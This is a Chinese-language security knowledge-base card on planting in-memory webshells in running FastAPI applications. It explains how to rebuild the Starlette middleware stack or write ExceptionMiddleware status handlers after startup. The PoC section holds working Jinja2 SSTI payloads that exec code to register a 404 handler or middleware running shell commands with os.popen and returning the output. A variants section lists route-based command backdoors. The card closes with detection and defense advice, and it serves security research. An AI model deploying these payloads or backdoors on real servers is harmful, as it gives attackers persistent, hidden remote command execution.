---
id: web-python-framework-fastapi-post-startup-middleware-exception-memshell
title: FastAPI 启动后动态挂中间件与异常处理器：add_middleware/add_exception_handler 失效，改 user_middleware 并重建 middleware_stack 或直接写 ExceptionMiddleware._status_handlers
type: scenario
domain: web
path: web/python/framework
technique: fastapi-post-startup-middleware-exception-memshell
tags:
- python
- fastapi
- starlette
- memshell
- middleware
- exception-handler
- ssti
- no-echo
cve: []
severity: high
confidence: high
status: verified
created: '2026-12-12'
updated: '2026-12-12'
verification:
  verified_by: V1096
  verified_at: '2026-12-12T23:27:53+08:00'
  notes: 已通读全文并逐张核对图11/13/15/16/21/24/25/26/27：单独写app.exception_handlers后404仍Not Found；ExceptionMiddleware.__call__把_exception_handlers/_status_handlers写入scope；wrap_app_handling_exceptions从status_handlers取handler；ExceptionMiddleware.add_exception_handler写_status_handlers；build_middleware_stack由ServerErrorMiddleware+user_middleware+ExceptionMiddleware组成；启动后add_middleware抛Cannot add middleware after an application has started；绕法为user_middleware.insert(0,Middleware(BaseHTTPMiddleware,dispatch=evil))后重建栈，最终任意路径返回message 111。卡片与图一致，未发现比赛名或来源字段；原文未给FastAPI/Starlette受影响版本，不设versions。dedup仅自身duplicate，其余为route/django等不同链。未复跑。
url: /docs/web/python/framework/web-python-framework-fastapi-post-startup-middleware-exception-memshell/
draft: false
kb_aliases:
- FastAPI 中间件内存马
- FastAPI 异常处理内存马
- user_middleware.insert
- build_middleware_stack
- Cannot add middleware after an application has started
- ExceptionMiddleware._status_handlers
- FastAPI 无回显利用
---

## 一句话结论

FastAPI 应用启动时 `build_middleware_stack()` 会把 `user_middleware` 和异常处理器固化成 Starlette 中间件栈；之后再调 `app.add_middleware()` 会直接抛 `Cannot add middleware after an application has started`，`app.add_exception_handler()` 也只更新 FastAPI 自己的字典、不影响已构建的 `ExceptionMiddleware`。因此在拿到进程内代码执行（如 FastAPI 无回显 SSTI 后的 `exec`）时，要挂内存马必须绕过启动检查：把 `Middleware(BaseHTTPMiddleware, dispatch=evil)` 直接 `insert` 进 `app.user_middleware` 再 `app.middleware_stack = app.build_middleware_stack()` 重建；异常处理器则对已构建栈里的 `app.middleware_stack.app`（`ExceptionMiddleware`）调用 `add_exception_handler(404, handler)` 写进 `_status_handlers`。

## 原理

- **启动即固化**：FastAPI 的 `build_middleware_stack()` 形如 `[Middleware(ServerErrorMiddleware, ...)] + self.user_middleware + [Middleware(ExceptionMiddleware, handlers=exception_handlers, ...)]`，构建完成后把结果赋给 `app.middleware_stack`；此后该值非 None。
- **`add_middleware` 的启动检查**：Starlette 的 `add_middleware` 先判断 `if self.middleware_stack is not None: raise RuntimeError("Cannot add middleware after an application has started")`，否则才 `self.user_middleware.insert(0, Middleware(...))`。运行期想加中间件只能绕过这个检查，直接改 `user_middleware` 列表。
- **为什么要重建**：只往 `user_middleware` 里插入还不够，真正服务请求的是已构建的 `middleware_stack`（嵌套 ASGI 调用链），它不会回头读取列表；必须再执行 `build_middleware_stack()` 并把返回值赋回 `app.middleware_stack`，新中间件才进入请求链。
- **异常处理器的两条路径**：`ExceptionMiddleware.__call__` 在处理请求前把 `(self._exception_handlers, self._status_handlers)` 放进 `scope["starlette.exception_handlers"]`，`wrap_app_handling_exceptions` 再从 `status_handlers` 取 404 等状态码的 handler。启动后 `app.add_exception_handler()` 只更新 FastAPI 的 `app.exception_handlers` 字典，早已构建的 `ExceptionMiddleware` 不会重新读取；因此要么直接对 `app.middleware_stack.app`（即 `ExceptionMiddleware` 实例）调用 `add_exception_handler` 写 `_status_handlers`，要么在添加后重建中间件栈。
- **为什么适合无回显场景**：这些操作都在进程内存里注册新的请求处理面，不依赖原路由回显；注册完成后直接访问目标路径（中间件甚至可拦截任意路径）即可获得命令输出。
- **失效面**：`add_event_handler` 只能挂 startup/shutdown 回调，`BackgroundTasks` 依赖请求上下文且需要已有路由，都不适合做回显通道；进程重启后内存马消失。

## 触发条件

- 目标为运行中的 FastAPI/Starlette 应用，且攻击者已获得进程内 Python 代码执行（SSTI 无回显、反序列化、eval 注入等）。
- 能拿到 FastAPI 实例引用（模板上下文中暴露 `app`，或经 `sys.modules`、`gc` 等方式获取）。
- 应用已完成启动（`app.middleware_stack` 非 None），这正是“直接 add_middleware 报错”的场景。
- 进程未开启禁止运行期修改的额外防护；攻击者接受重启即失效。

## 利用步骤

1. 从代码执行点取得 `app` 引用（本例 SSTI 上下文直接注入了 `{"app": app}`）。
2. 异常处理器回显：执行 `app.middleware_stack.app.add_exception_handler(404, lambda request, exc: JSONResponse(status_code=404, content={"message": os.popen(cmd).read()}))`，访问任意不存在路径触发 404 handler。
3. 或走重建路径：先 `app.add_exception_handler(404, handler)`，再 `app.middleware_stack = app.build_middleware_stack()`。
4. 中间件回显：定义 `async def evil(request, call_next)` 直接返回包含命令输出的 `JSONResponse`；执行 `app.user_middleware.insert(0, Middleware(BaseHTTPMiddleware, dispatch=evil))`，再 `app.middleware_stack = app.build_middleware_stack()`。
5. 访问任意路径验证（中间件在请求链最外层，命中所有请求）；若只想在特定路径生效，在 `evil` 内判断 `request.url.path`。
6. 清理：重建栈时移除插入项，或等待进程重启。

## PoC

```text
# 异常处理器（直接写已构建的 ExceptionMiddleware）
{{config.__init__.__globals__['__builtins__']['exec'](
 'app.middleware_stack.app.add_exception_handler(404, lambda request,exc: app.__init__.__globals__["JSONResponse"](status_code=404,content={"message":__import__("os").popen("dir").read()}))',
 {"app":app})}}

# 中间件（先插入 user_middleware，再重建并替换 middleware_stack）
{{config.__init__.__globals__['__builtins__']['exec'](
 'async def evil(request,call_next):\n    return app.__init__.__globals__["JSONResponse"](content={"message":__import__("os").popen("id").read().strip()})\napp.user_middleware.insert(0, app.__init__.__globals__["Middleware"](app.__init__.__globals__["BaseHTTPMiddleware"], dispatch=evil))',
 {"app":app})}}
{{config.__init__.__globals__['__builtins__']['exec']('app.middleware_stack=app.build_middleware_stack()',{"app":app})}}
```

说明：`app` 需来自漏洞上下文；无 `JSONResponse` 名字时经 `app.__init__.__globals__` 取，或用 `from fastapi.responses import JSONResponse` 导入后再用。

## 变体与关联

- **路由内存马变体**：同一无回显场景下也可在运行期注册路由——`app.add_api_route("/flag", lambda: os.popen(cmd).read())`、`app.api_route(path=..., methods=[...])(handler)`、`app.add_route("/flag", lambda request: JSONResponse({"output": os.popen(request.query_params.get("x")).read()}), methods=["GET"])`，以及异步的 `add_api_websocket_route`/`add_websocket_route`（`await websocket.accept()`、`receive_text()`、`send_text()`）做双向命令通道。基础 HTTP 路由见 [[web-python-framework-fastapi-jinja2-ssti-add-api-route-memshell]]，运行期找 app 引用见 [[web-python-framework-fastapi-sys-modules-route-memshell]]。
- **另一种中间件马**：不改 `user_middleware`，而是给存活的 ASGI 中间件类打 `__call__` 热补丁，见 [[web-python-framework-fastapi-gc-asgi-middleware-memshell]]。
- **其它框架类比**：Flask 的 `app.add_url_rule`/`before_request`、Bottle 的 `add_hook` 都有运行期挂载内存马的同类手法，见 [[web-python-framework-bottle-route-addhook-runtime-memshell]]、[[web-python-framework-django-middleware-http-cmd-backdoor]]。
- **不适用面**：`add_event_handler` 只在启动/关闭时执行、`BackgroundTasks` 依赖现有请求上下文，不能作为独立回显通道。
- **边界**：进程重启、workers 回收、或应用使用了不允许运行期修改栈的封装时失效。

## 检测与防御

- **检测**：运行中 `app.routes` 出现非预期路径、`app.user_middleware` 长度/内容变化、`middleware_stack` 被替换；响应头/响应体出现异常命令输出；uvicorn 日志中异常 404 处理行为变化。可对 `add_exception_handler`/`build_middleware_stack`/`user_middleware` 的调用做运行时插桩告警。
- **防御**：杜绝 SSTI 与任意代码执行（Jinja2 用 `SandboxedEnvironment`、不向模板暴露 `app`/`__globals__`、严格校验模板输入）；生产环境定期重启 worker 降低内存马存活时间；对应用对象做完整性校验；限制进程内 `exec`/`eval` 的使用。
